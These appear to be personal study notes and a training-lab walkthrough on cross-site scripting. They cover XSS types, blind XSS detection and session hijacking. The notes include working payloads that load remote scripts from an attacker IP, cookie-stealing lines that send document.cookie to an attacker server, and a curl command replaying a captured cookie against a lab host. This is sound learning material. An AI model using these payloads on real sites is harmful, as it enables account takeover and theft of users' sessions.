As XSS attacks execute JavaScript code within the browser.
## Types of XSS

There are three main types of XSS vulnerabilities:

|Type|Description|
|---|---|
|`Stored (Persistent) XSS`|The most critical type of XSS, which occurs when user input is stored on the back-end database and then displayed upon retrieval (e.g., posts or comments)|
|`Reflected (Non-Persistent) XSS`|Occurs when user input is displayed on the page after being processed by the backend server, but without being stored (e.g., search result or error message)|
|`DOM-based XSS`|Another Non-Persistent XSS type that occurs when user input is directly shown in the browser and is completely processed on the client-side, without reaching the back-end server (e.g., through client-side HTTP parameters or anchor tags)|

To check stored -> Reload the website if same message/payload occurs that means it is stored in back end.

Reflected -> A vulnerability where a website takes user input from a request (URL or form) and reflects it in the HTTP response without proper sanitization or output encoding, allowing JavaScript to execute in the victim's browser.
```
http://example.com/search?query=<script>alert(1)</script>
```

#### Blind XSS Discovery
A Blind XSS vulnerability occurs when the vulnerability is triggered on a page we don't have access to.

Blind XSS only occurs thru the form that are only accessible by certain users only such as Contact Forms, Support Tickets, HTTP User-Agent Header, Reviews only Admins can see those.


To Detect: We can use JavaScript payload and test every field that way if our script gets executed we get a callback/listener to our machine confirming that certain field is vulnerable.

```
<script src="http://OUR_IP/script.js"></script>
```

We can change the requested script name from `script.js` to the name of the field we are injecting in, such that when we get the request in our VM, we can identify the vulnerable input field that executed the script, as follows:

```
<script src="http://OUR_IP/username"></script>
```

If we get a request for `/username`, then we know that the `username` field is vulnerable to XSS, and so on.

[PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection#blind-xss):

We can use this.
```
<script src=http://OUR_IP></script> '><script src=http://OUR_IP></script> "><script src=http://OUR_IP></script> javascript:eval('var a=document.createElement(\'script\');a.src=\'http://OUR_IP\';document.body.appendChild(a)') <script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//OUR_IP");a.send();</script> <script>$.getScript("http://OUR_IP")</script>
```

```
e1ghtynine@htb[/htb]$ mkdir /tmp/tmpserver
e1ghtynine@htb[/htb]$ cd /tmp/tmpserver
e1ghtynine@htb[/htb]$ sudo php -S 0.0.0.0:80
PHP 7.4.15 Development Server (http://0.0.0.0:80) started
```

#### Session Hijacking
Once we know what field is vulnerable and what payload is working we can perform this attack.

```
document.location='http://OUR_IP/index.php?c='+document.cookie; new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

Can use any of these of two.

We can write any of these code into script.js which will be hosted on your VM aswell. 
```
new Image().src='http://OUR_IP/index.php?c='+document.cookie
```
Now we can change the url in the xss payload we found earlier to use /script.js
```
<script src=http://OUR_IP/script.js></script>
```


TASK=========
![[Pasted image 20261122033511.png]]
I know what to grab and test blind XSS against. 
fullname username imgurl

```
<script src="http://10.10.14.170:8080/username"></script>
<script src="http://10.10.14.170:8080/fullname"></script>
<script src="http://10.10.14.170:8080/imgurl"></script>

"><script src="http://10.10.14.170:8080/fullname"></script>
"><script src="http://10.10.14.170:8080/username"></script>
"><script src="http://10.10.14.170:8080/imgurl"></script>
```

Tried these all but only 
"><script src="http://10.10.14.170:8080/imgurl"></script>
worked showing this payload and imgurl field is vulnerable.

Now we will session hijack
I went to tmpserver
created script.js
```
new Image().src='http://OUR_IP:PORT/index.php?c='+document.cookie;
```

Then

```
sudo php -S 0.0.0.0:80
```

Submitted form with 
```
"><script src="http://10.10.14.170:8080/script.js"></script>
```

![[Pasted image 20261122041309.png]]

```
curl -i -b "cookie=c00k1355h0u1d8353cu23d" http://10.129.208.18/hijacking/login.php
```

